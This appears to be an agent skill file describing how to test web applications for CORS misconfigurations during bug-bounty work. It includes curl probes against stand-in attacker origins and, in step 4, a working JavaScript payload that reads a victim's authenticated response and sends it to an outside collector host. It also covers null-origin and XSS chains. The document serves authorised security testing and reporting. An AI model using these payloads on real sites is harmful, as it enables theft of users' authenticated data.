---
name: cors-misconfig
description: CORS misconfig: origin reflection, null origin, credentialed theft
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, web]
metadata:
  hermes:
    tags: [cors, web, recon, exploitation, bugbounty]
    related_skills: [api-hacking, xss-deepdive, web-exploitation, bug-bounty-reporting]
---

# CORS Misconfiguration Testing

Misconfigured CORS turns any victim's browser into a data exfiltration channel: if the server reflects attacker-controlled origins or accepts `null` while answering `Access-Control-Allow-Credentials: true`, an attacker page can read authenticated responses cross-origin. Test the origin-handling logic directly, then chain to impact.

## When to Use
- API or app sets `Access-Control-Allow-Origin` on responses; check what origins are accepted.
- Response carries `Access-Control-Allow-Credentials: true` or you see cookies/auth headers used cross-origin.
- Origin/Referer header handling looks dynamic (echoed, allowlisted by pattern, or `null` accepted).
- Chaining: an XSS or HTML-injection point exists and you want full authenticated-data theft via the victim's browser.

## Procedure

1. Baseline the CORS surface.
   *Check:* `curl -sI -H "Origin: https://evil.example" https://target/api/me | grep -i "access-control"` — record ACAO, ACAC, `Vary`, and whether the origin is echoed, a wildcard, or absent.

2. Test origin reflection variants.
   *Check:* Replay with `Origin: https://untrustedexample.com` (suffix/prefix match bypass of `trustedexample.com`), `Origin: https://target.com.evil.example`, `Origin: https://eviltarget.com`, `Origin: null`, and a subdomain the allowlist explicitly permits (e.g. a user-controlled subdomain). Echo of any attacker-controlled origin = finding.

3. Test methods/headers and POST-body origin handling.
   *Check:* Send `Access-Control-Request-Method: POST` / `--request-headers: X-Custom` preflights; also send the origin inside the POST body for endpoints that parse it server-side. Confirm the preflight `Allow-*` response grants what you need.

4. Build the credential-theft PoC when ACAC is true with a reflected origin.
   *Check:* Serve a page: `fetch('https://target/api/me',{credentials:'include'}).then(r=>r.text()).then(t=>fetch('https://collector/'+encodeURIComponent(t)))` and a matching preflight responder. With victim cookies, the collector receives the authenticated body.

5. Chain null-origin and iframe-sandbox vectors.
   *Check:* Host the PoC in a sandboxed iframe (`<iframe sandbox="allow-scripts" src=...>`) so the browser sends `Origin: null`; if the server accepts `null` + ACAC true, the theft works from any embedding page. Chain XSS: if origin is echoed, an XSS'd subdomain or reflected origin turns any script injection into full read access.

6. Verify caching/Vary behavior.
   *Check:* Request the same URL with two different Origins from cache perspective: `curl -s -H "Origin: https://a.example" URL -D- -o /dev/null` then repeat with `Origin: https://b.example`. If ACAO is cached without `Vary: Origin`, one user's reflected origin can poison another's response — separate finding class.

## Pitfalls
- A wildcard `*` with ACAC true is invalid per spec — browsers reject it; don't report `*` alone as credentialed theft unless a specific origin is also reflected.
- `null` origin appears legitimately for local files and sandboxed iframes; confirm the server actually echoes `null` in ACAO before claiming exploitability.
- Suffix/prefix match bypasses live in sloppy allowlist code (`endsWith('trustedexample.com')` matches `untrustedexample.com`; `indexOf` matches `https://target.com.evil.example`) — test both directions.
- Some frameworks only emit CORS headers on preflight or on specific routes; test each route family, not the homepage.
- `Origin` is controlled by the browser; a "reflected" origin found only via curl may still be real, but validate in a real browser before reporting.
- Don't confuse CORS (read protection) with CSRF (write protection); a CORS finding without ACAC/echo is usually just CSRF risk.

## Verification (MANDATORY)
1. Fresh reproduce: rerun the exact curl/PoC sequence in a clean shell and paste raw output (request headers + response ACAO/ACAC lines + collector receiving the authed body) into the finding.
2. Negative control: rerun with a clearly non-allowed origin (e.g. `https://definitely-not-allowed.example`). If it is ALSO reflected, the "allowlist bypass" framing is wrong — reclassify as full reflection; if not reflected, your bypass claim stands.
3. Artifact check (within 60s): confirm the PoC HTML, collector log line, and curl transcripts exist on disk (`ls -la poc/ artifacts/`), timestamps within the last minute.
4. Verdict: mark CONFIRMED only with a browser-side fetch returning authenticated data; mark REJECTED and delete all PoC files if the negative control matches the positive (server reflects everything only in some non-exploitable way, e.g. behind auth you lack).

## Handoff
- api-hacking: fold CORS findings into API endpoint testing; use the same curl harness for header-level probing.
- xss-deepdive: an echoed origin plus XSS on any allowlisted origin yields credentialed cross-origin reads; chain the two reports.
- bug-bounty-reporting: report impact as "authenticated data theft from victims' browsers (session-cookie read)", with PoC video of the collector receiving data — not as "CORS misconfiguration" (which is often triaged as informational).
